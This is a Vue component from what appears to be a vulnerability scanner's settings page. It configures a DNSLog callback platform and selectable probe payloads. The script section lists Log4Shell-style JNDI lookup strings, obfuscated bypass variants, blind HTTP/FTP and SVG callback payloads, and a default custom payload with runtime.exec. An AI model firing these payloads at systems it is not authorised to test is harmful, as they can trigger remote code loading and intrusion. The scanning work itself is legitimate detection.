<template>
  <div class="priv-page">
    <!-- ===== 子导航 tab（2026-09-21 拆分：DNSLog扫描配置 / 全局扫描过滤规则）=====
         样式沿用全局Hook配置的 hook-sub-navigation-top / hook-sub-nav-tab 三件套，
         与 AiAgentPanel 的 ai-sub-nav 同源，保持整个界面子导航观感一致。 -->
    <nav class="hook-sub-navigation-top">
      <button
          class="hook-sub-nav-tab"
          :class="{ 'hook-active': activeTab === 'dnslog' }"
          @click="activeTab = 'dnslog'"
      >
        <svg class="hook-tab-icon" width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/>
          <path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/>
        </svg>
        {{ $t('PrivConn.Tab.DnslogScan') }}
      </button>
      <button
          class="hook-sub-nav-tab"
          :class="{ 'hook-active': activeTab === 'scanFilter' }"
          @click="activeTab = 'scanFilter'"
      >
        <svg class="hook-tab-icon" width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <polygon points="22 3 2 3 10 12.46 10 19 14 21 14 12.46 22 3"/>
        </svg>
        {{ $t('PrivConn.Tab.ScanFilter') }}
      </button>
    </nav>

    <!-- DNSLog 扫描配置（原页面内容原样保留，仅外层改为受 tab 控制显示） -->
    <div v-show="activeTab === 'dnslog'" class="privilege-container">
    <!-- 基础配置卡片 -->
    <div class="config-card">
      <div class="card-header">
        <svg class="header-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"/>
        </svg>
        <span class="card-title">{{ $t('PrivConn.Title') }}</span>
      </div>
      <div class="card-body">
        <div class="form-row">
          <!-- 💡 核心修改：使用平台改造成好看的下拉框 -->
          <div class="form-group">
            <label class="form-label">{{ $t('PrivConn.Field.UsePlatform') }}</label>
            <div class="select-wrapper">
              <select
                  class="form-select"
                  v-model="pluginState.platform"
                  @change="handlePlatformChange"
              >
                <option value="dnslog.dns.secscan.cn:81">dnslog.dns.secscan.cn:81</option>
                <option value="DNSLog">{{ $t('PrivConn.Field.BuiltinDnslog') }}</option>
                <option value="自定义">{{ $t('ai.timeWindow.preset.custom') }}</option>
              </select>
              <!-- 下拉框右侧精致的三角箭头小图标 -->
              <div class="select-icon">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5">
                  <polyline points="6 9 12 15 18 9"></polyline>
                </svg>
              </div>
            </div>
          </div>

          <div class="form-group">
            <label class="form-label">{{ $t('PrivConn.Field.PlatformUrl') }}</label>
            <input
                type="text"
                class="form-input"
                placeholder="http://example.com"
                v-model="pluginState.platformUrl"

            />
          </div>
        </div>
        <label class="checkbox-label">
          <input
              type="checkbox"
              class="modern-checkbox"
              v-model="pluginState.mergeParams"
          />
          <span class="checkbox-custom"></span>
          <span class="checkbox-text">{{ $t('PrivConn.Field.MergeParams') }}</span>
        </label>
      </div>
    </div>

    <!-- 扫描策略卡片 -->
    <div class="config-card">
      <div class="card-header">
        <svg class="header-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/>
        </svg>
        <span class="card-title">{{ $t('PrivConn.Section.PolicyOptions') }}</span>
      </div>
      <div class="card-body">
        <div class="strategy-grid">
          <label
              v-for="(opt, idx) in availableStrategies"
              :key="idx"
              class="strategy-item"
              :class="{ 'strategy-active': pluginState.strategies[idx] }"
              :title="opt.payload"
          >
            <input
                type="checkbox"
                class="modern-checkbox"
                v-model="pluginState.strategies[idx]"
            />
            <span class="checkbox-custom"></span>
            <div class="strategy-text-wrapper">
              <span class="strategy-label-name">{{ opt.name }}</span>
              <span class="strategy-payload-preview">{{ opt.payload }}</span>
            </div>
          </label>
        </div>

        <!-- 自定义 Payload -->
        <div v-if="pluginState.strategies[availableStrategies.length - 1]" class="custom-payload-section">
          <label class="form-label payload-label">{{ $t('PrivConn.Field.CustomPayloadChain') }}</label>
          <textarea
              v-model="pluginState.customPayload"
              class="payload-textarea"
              :placeholder="$t('PrivConn.Ph.CustomPayload')"
              rows="6"
          ></textarea>
        </div>
      </div>
    </div>

    <!-- 操作按钮 -->
    <div class="action-bar">
      <button class="btn btn-execute" @click="savePluginSettings">
        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <path d="M19 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11l5 5v11a2 2 0 0 1-2 2z"/>
          <polyline points="17 21 17 13 7 13 7 21"/>
          <polyline points="7 3 7 8 15 8"/>
        </svg>
        {{ $t('PrivConn.Action.SaveConfig') }}
      </button>
    </div>
    </div>

    <!-- 全局扫描过滤规则（扫描前门禁）：规则由控制器统一下发到扫描节点与 AiAgent -->
    <ScanFilterRules v-if="activeTab === 'scanFilter'" />
  </div>
</template>

<script setup lang="ts">
import { useI18n } from 'vue-i18n'
import { reactive, ref, computed, onMounted, onUnmounted } from 'vue'
import { $alert } from '@/components/js/utils/alert'
import tcpBus from '@/components/js/utils/tcpBus'
import { safeParseMessage } from '@/components/js/tools'
import { restoreStrategySelection } from '@/components/js/utils/privilegeStrategy'
import ScanFilterRules from '@/components/ScanFilterRules.vue'


const { t } = useI18n()

// activeTab 子导航：dnslog=DNSLog扫描配置（原页面） scanFilter=全局扫描过滤规则（2026-09-21 新增）
const activeTab = ref<'dnslog' | 'scanFilter'>('dnslog')
interface StrategyOption {
  name: string
  payload: string
}

const availableStrategies = computed<StrategyOption[]>(() => ([
  { name: t('PrivConn.Payload.JndiLdap'), payload: '${jndi:ldap://TestSecScan/index}' },
  { name: t('PrivConn.Payload.JndiLdapCaseObfuscation'), payload: '${JnDi:LDap://TestSecScan/index}' },
  { name: t('PrivConn.Payload.JndiRmi'), payload: '${Jndi:RMI://TestSecScan/index}' },
  { name: t('PrivConn.Payload.LowerNestedA'), payload: '${${lower:${lower:jndi}}:${lower:rmi}://TestSecScan}' },
  { name: t('PrivConn.Payload.LowerNestedB'), payload: '${${lower:jndi}:${lower:rmi}://TestSecScan}' },
  { name: t('PrivConn.Payload.LowerSplitA'), payload: '${${lower:j}${lower:n}${lower:d}i:${lower:rmi}://TestSecScan}' },
  { name: t('PrivConn.Payload.LowerSplitB'), payload: '${${lower:j}${lower:n}${lower:d}i:${lower:r}m${lower:i}://TestSecScan}' },
  { name: t('PrivConn.Payload.JndiDns'), payload: '${jndi:dns://TestSecScan}' },
  { name: t('PrivConn.Payload.EmptySemicolonBypass'), payload: '${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://TestSecScan}' },
  { name: t('PrivConn.Payload.HttpBlind'), payload: 'http://TestSecScan' },
  { name: t('PrivConn.Payload.FtpBlind'), payload: 'ftp://TestSecScan' },
  { name: t('PrivConn.Payload.PlainFlag'), payload: 'TestSecScan' },
  {
    name: t('PrivConn.Payload.SvgExfil'),
    payload: '<?xml version="1.0" encoding="UTF-8" standalone="no"?><svg xmlns:svg="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200"><image height="30" width="30" xlink:href="http://TestSecScan" /></svg>'
  },
  { name: t('PrivConn.Field.CustomPayload'), payload: '' }
]))

const pluginState = reactive({
  platform: 'dnslog.dns.secscan.cn:81', // 🚀 默认选中第一个
  platformUrl: 'http://t*.dns.secscan.cn:81/aaa*', // 🚀 默认设置初始 URL
  mergeParams: false,
  strategies: Array(availableStrategies.value.length).fill(false),
  customPayload: `\${rmi://TestSecScan/}\n\${jndi:dns://TestSecScan}\n\${jndi:rmi://TestSecScan/obj}\n\${runtime.exec('ping TestSecScan')}`
})

// 控制器自动申请到的内置 DNSLog 反连地址（如 asedfg*.dns.secscan.cn）
const autoDnsLogUrl = ref<string>('')
let unsubscribeBus: (() => void) | null = null

// 是否已完成一次完整回显。AutoDnsLogPluginConfig 会在每次反连命中时重复广播，
// 若每次都套用会把用户正在编辑的勾选/自定义内容冲掉——故仅在首次收到时做完整回显，
// 之后只刷新自动申请的反连地址。
let privilegeRestored = false

// 订阅控制器推送的自动反连配置（WS 连接成功自动申请后由控制器下发）
// 2026-09-12：首次收到时回显已保存的特权扫描策略——控制器在 GUI 注册/重连时下发完整
// DnsLogPluginConfig（含 Payloads 清单），据此恢复平台/URL/合并参数与勾选项，
// 解决「重启后勾选全部变未选中」（此前组件只回显 URL，从不恢复 Payloads 勾选）。
const applyDnsLogConfig = (d: any): void => {
  if (!d) return
  // 自动申请的反连地址始终刷新（供内置 DNSLog 平台显示）
  if (d.DnsLogUrl) autoDnsLogUrl.value = d.DnsLogUrl
  if (privilegeRestored) return
  privilegeRestored = true
  // 1. 平台 / URL / 合并参数回显（仅在控制器带值时覆盖）
  if (d.Platform) pluginState.platform = d.Platform
  if (d.PlatformUrl) pluginState.platformUrl = d.PlatformUrl
  if (typeof d.MergeParams === 'boolean') pluginState.mergeParams = d.MergeParams
  // 2. Payloads → 勾选项恢复（映射逻辑抽到 utils/privilegeStrategy.ts，带单测）
  // availableStrategies 是 computed 的 ref，必须取 .value —— 直接传 ref 会让
  // restoreStrategySelection 里的 options.map 抛 "options.map is not a function"，
  // 被 tcpBus 的订阅回调 try/catch 兜住，只在控制台/日志刷屏、勾选恢复静默失效。
  const restored = restoreStrategySelection(
    Array.isArray(d.Payloads) ? d.Payloads : [],
    availableStrategies.value,
    pluginState.customPayload
  )
  restored.strategies.forEach((v, i) => { pluginState.strategies[i] = v })
  pluginState.customPayload = restored.customPayload
}

const handleAutoDnsLogConfig = (commStr1: string, commStr2: string, commStr3: string, commStr4: string, source: any, data: any): void => {
  if (commStr2 !== 'AutoDnsLogPluginConfig') return
  let strData: string
  if (typeof data === 'string') strData = data
  else if (data instanceof Uint8Array || Array.isArray(data)) strData = new TextDecoder('utf-8').decode(new Uint8Array(data))
  else return
  const msg = safeParseMessage(strData)
  if (!msg) return
  const d = msg.Data || {}
  applyDnsLogConfig(d)
  // 当前正处于内置 DNSLog 平台时，用控制器自动申请的地址刷新平台 URL
  if (pluginState.platform === 'DNSLog' && (d.DnsLogUrl || '')) {
    pluginState.platformUrl = 'http://' + d.DnsLogUrl
  }
}

onMounted(() => {
  unsubscribeBus = tcpBus.on('dnslog_auto_config', handleAutoDnsLogConfig)
})

onUnmounted(() => {
  if (unsubscribeBus) unsubscribeBus()
})

//下拉框选择改变时的联动事件
const handlePlatformChange = () => {
  if (pluginState.platform === 'dnslog.dns.secscan.cn:81') {
    pluginState.platformUrl = 'http://t*.dns.secscan.cn:81/aaa*'
  } else if (pluginState.platform === 'DNSLog') {
    // 有控制器自动申请的内置 DNSLog 反连地址时优先使用，否则保留默认占位
    pluginState.platformUrl = autoDnsLogUrl.value
        ? 'http://' + autoDnsLogUrl.value
        : 'http://local.dnslog.internal:8080/'
  } else if (pluginState.platform === '自定义') {
    pluginState.platformUrl = '' // 让用户自由输入
  }
}
const savePluginSettings = async () => {
  try {
    // 1. 提取被勾选的内置选型 Payload 数组
    // availableStrategies 是 computed ref，必须取 .value 才能调用数组方法
    // （直接 .filter 会抛 "r.filter is not a function"，表现为点保存报「保存失败」）
    const selectedBuiltInPayloads = availableStrategies.value
        .filter((_, idx) => pluginState.strategies[idx])
        .map(opt => opt.payload)

    // 2. 将自定义 Payload 按行切分，保留原始格式（包括 0x 十六进制等）
    const customPayloadLines = pluginState.customPayload
        .split('\n')
        .map(line => line.trim())
        .filter(line => line.length > 0)

    // 将内置和自定义的 Payload 合并为一个扁平的数组
    // 这样后端只需循环处理这一个 Payloads 列表即可
    const allPayloads = [...selectedBuiltInPayloads, ...customPayloadLines]

    const result = {
      CommandA: "SaveDnsLogPluginConfig",
      Data: {
        Platform: pluginState.platform,
        PlatformUrl: pluginState.platformUrl,
        MergeParams: pluginState.mergeParams,
        Payloads: allPayloads
      }
    }

    if (window.api?.TcpSend) {
      await window.api?.TcpSend("MainGui", result.CommandA, "scan", "", JSON.stringify(result))
      $alert.success(t('common.saveSuccess'), t('PrivConn.Alert.SyncedToBackend'))
    } else {
      console.warn("未检测到 window.api?.TcpSend API 绑定", result)
      $alert.success(t('PrivConn.Alert.SavedLocal'), t('PrivConn.Alert.ConfigUpdated'))
    }
  } catch (error: any) {
    $alert.error(t('common.saveFailed'), error?.message || t('PrivConn.Alert.SyncError'))
  }
}


</script>

<style src="@/components/css/PrivilegePluginConfig/Log4j.css" scoped></style>

<style scoped>
/* ===== 子导航 tab（2026-09-21 内置插件配置拆分）=====
   样式与全局Hook配置 HookTrafficManager.vue 的 hook-sub-nav-* 保持一致 */
.priv-page {
  height: 100%;
  display: flex;
  flex-direction: column;
  background: #f5f6f8;
/*  padding: 8px;
  gap: 8px;*/
  box-sizing: border-box;
}
.hook-sub-navigation-top {
  display: flex;
  gap: 4px;
  background: white;
  padding: 4px 8px;
  border: 1px solid #dee2e6;
  border-radius: 6px;
  flex-shrink: 0;
}
.hook-sub-nav-tab {
  padding: 6px 12px;
  font-size: 12px;
  border: 1px solid #dee2e6;
  border-radius: 4px;
  background: white;
  cursor: pointer;
  display: flex;
  align-items: center;
  gap: 4px;
  color: #495057;
  transition: all 0.2s;
}
.hook-sub-nav-tab:hover {
  background: #e9ecef;
}
.hook-sub-nav-tab.hook-active {
  background: #007bff;
  color: white;
  border-color: #007bff;
}
.hook-tab-icon {
  flex-shrink: 0;
}
/* tab 内容区占满剩余高度（.privilege-container 自身是 height:100% + overflow-y:auto） */
.priv-page > .privilege-container {
  flex: 1;
  min-height: 0;
  padding: 8px;
}
</style>
